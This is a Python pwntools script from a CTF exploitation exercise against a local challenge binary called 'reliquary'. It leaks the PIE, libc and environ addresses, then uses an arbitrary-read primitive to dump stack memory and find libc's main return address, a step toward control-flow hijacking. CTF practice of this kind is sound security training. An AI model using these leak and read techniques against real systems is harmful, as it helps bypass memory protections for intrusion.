import sys, time
sys.path.insert(0,'.')
from exploit import *
from pwn import *
context.log_level='error'
TESTENV='/home/thinh/ctf/bypassctf/scratch/92/testenv'
t=process(['./ld-linux-x86-64.so.2','--library-path','.','./reliquary'],cwd=TESTENV)
r=Reliquary(t)
pie=r.setup(); libc=r.leak_libc(); env=r.leak_environ()
print('pie',hex(pie),'libc',hex(libc),'env',hex(env))
print('target', hex(libc+LIBC_MAIN_RET))
envpage=env & ~0xfff
start=envpage-0x1000
try:
    d=r.arb_read(start,0x2000)
    print('read len',len(d))
except Exception as e:
    print('read exc',e); d=b''
if d:
    hits=[]
    for i in range(0,len(d)-8,8):
        v=u64(d[i:i+8])
        if libc <= v < libc+0x230000:
            hits.append((hex(start+i), hex(v-libc)))
    print('libc ptrs:', hits)
    for i in range(0,len(d)-8,8):
        if u64(d[i:i+8])==libc+LIBC_MAIN_RET:
            print('FOUND at', hex(start+i), 'env-ret=', hex(env-(start+i)))
    # dump around env
    off=env-start
    print('env offset in dump', hex(off))
    for j in range(max(0,off-0x100), min(len(d),off+0x80), 8):
        print(hex(start+j), hex(u64(d[j:j+8])))
t.close()
